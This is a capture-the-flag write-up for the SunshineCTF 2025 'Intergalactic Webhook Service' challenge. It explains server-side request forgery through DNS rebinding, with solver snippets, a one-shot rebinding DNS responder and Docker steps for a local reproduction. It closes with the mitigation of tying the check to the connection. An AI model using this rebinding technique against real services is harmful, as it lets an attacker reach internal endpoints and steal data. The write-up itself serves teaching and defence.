# Intergalactic Webhook Service: the DNS answer changed between questions

*SunshineCTF 2025 · web*

The handout gives us a webhook service: we register a URL, then ask the server to send a request to it. The flag is served on a separate port bound to loopback, so it is reachable only from inside the target's own network namespace. We need the webhook client to make that internal request for us. This is server-side request forgery (SSRF).

The service resolves the submitted hostname and rejects private, loopback, link-local, and reserved addresses. A direct URL using `127.0.0.1` fails that check. The opening is that the checker and the HTTP client resolve the hostname separately. With DNS rebinding, we change the hostname's answer between those two operations.

> **Idea:** have a controlled hostname resolve to a public address during registration and trigger-time validation, then resolve to `127.0.0.1` when `requests.post()` opens the connection.

## The check is not the connection

The supplied `src/app.py` starts the flag handler on loopback port 5001:

```python
HTTPServer(('127.0.0.1', 5001), FlagHandler).serve_forever()
```

The webhook code validates the URL with `socket.gethostbyname()` and later sends it through Requests:

```python
allowed, reason = is_ip_allowed(url)
if not allowed:
    return jsonify({'error': reason}), 400

resp = requests.post(url, timeout=5, allow_redirects=False)
```

`is_ip_allowed()` checks the IPv4 address returned by `socket.gethostbyname()`. It does not pass that address to Requests. Instead, `requests.post()` receives the original URL and resolves its hostname again when opening the connection. The first check therefore tells us nothing about a different address returned by the later lookup. Redirects are disabled, but this attack does not use a redirect.

Both registration and triggering perform validation. The local responder is designed around these three resolution steps:

| Lookup | Call site | Controlled answer |
| --- | --- | --- |
| 1 | `/register` validation | `8.8.8.8` |
| 2 | `/trigger` validation | `8.8.8.8` |
| 3 | `requests.post()` | `127.0.0.1` |

The first version of my rebinder switched after the registration request. `/trigger` promptly failed its own second validation step with a 400. Following the control flow rather than assuming there was one check made the fix obvious: loopback must be the *third* answer.

## A deliberately tiny local rebinder

[`rebind_dns.py`](rebind_dns.py) is a small UDP DNS responder for the lab. An A record maps a hostname to an IPv4 address. The script returns `8.8.8.8` for the first two questions and `127.0.0.1` afterward, with a time-to-live (TTL) of zero to discourage caching. The public address only needs to pass validation; the service does not connect to it during registration.

The answer selection comes directly from the responder:

```python
seen += 1
answer_ip = "8.8.8.8" if seen <= 2 else "127.0.0.1"
```

The counter is global: it counts every accepted DNS question, not just questions for `rebind.test`. Extra queries, retries, or caching can change the sequence, so this is a one-shot lab setup rather than a general DNS server. Start the responder fresh before each attempt and avoid sending it unrelated queries. The three application resolution steps need not correspond to exactly three network packets in every resolver environment.

[`solve.py`](solve.py) registers and triggers the URL. Its core flow, with response checks omitted, is:

```python
webhook_url = f"http://{args.host}:5001/flag"
webhook_id = session.post(f"{target}/register", data={'url': webhook_url}).json()['id']
result = session.post(f"{target}/trigger", data={'id': webhook_id}).json()
```

The request to `/flag` comes from the target's HTTP client. When its lookup returns `127.0.0.1`, that address refers to the target itself. The URL's port 5001 selects the internal flag handler, which accepts `POST /flag`. The trigger endpoint then returns the internal status code and response text in JSON, giving the flag back to the solver.

```mermaid
sequenceDiagram
    participant S as solve.py
    participant W as webhook service
    participant D as controlled DNS
    participant F as 127.0.0.1:5001
    S->>W: register rebind.test/flag
    W->>D: lookup 1
    D-->>W: public address
    S->>W: trigger saved webhook
    W->>D: lookup 2
    D-->>W: public address
    W->>D: lookup 3
    D-->>W: 127.0.0.1
    W->>F: POST /flag
    F-->>W: flag
```

## Local reproduction and an important flag distinction

The organizer's source is included as [`intergalactic-webhook-service-official-source.tar.gz`](intergalactic-webhook-service-official-source.tar.gz). Its runnable `src/flag.txt` intentionally contains `sun{test}`, so that is what the local image and screenshot return. The archive's top-level `flag.txt` records the historical static CTFd flag; it is not copied into the distributable container source. Treating those as the same file would make the local result look mysteriously wrong.

Run the following from this directory. Extract the source, build the application, and place the app and DNS responder on one Docker network. Set the **application container's** DNS server to the responder's address: it is the application's lookup that must change, not the solver's. The public webhook API is exposed on host port 31361; the internal flag handler remains on port 5001 inside the target:

```sh
iws_dir=$(mktemp -d)
tar -xzf intergalactic-webhook-service-official-source.tar.gz -C "$iws_dir"
docker build -t iws-local "$iws_dir/src"

docker network create iws-rebind
docker create --name iws-rebind-dns --user 0 --network iws-rebind \
  python:3.11-slim python /srv/rebind.py
docker cp rebind_dns.py iws-rebind-dns:/srv/rebind.py
docker start iws-rebind-dns
DNS_IP=$(docker inspect -f '{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}' iws-rebind-dns)

docker run -d --rm --name iws-local --network iws-rebind --dns "$DNS_IP" \
  -p 31361:8000 iws-local
python3 -m pip install requests
python3 solve.py --url http://127.0.0.1:31361 --host rebind.test
```

The included capture shows `internal status: 200` and `sun{test}`. Registration alone is not success: the trigger response must contain the internal handler's flag. If a repeated attempt fails validation immediately, check whether the responder's counter was reset.

![Local end-to-end rebinding run against the unmodified distributable image.](images/local-solver-run.png)

The missing connection between the check and the fetch is what makes the attack work. The approved address needs to be the address used for the connection. Redirect checks and outbound network restrictions can provide additional protection, but a hostname check by itself does not keep the later DNS answer fixed.

The original material is published in the [SunshineCTF 2025 archive](https://github.com/SunshineCTF/SunshineCTF-2025-Public/tree/main/Web/Intergalactic_Webhook_Service). This is a local reproduction of a retired CTF challenge, not guidance or a claim against a live service.
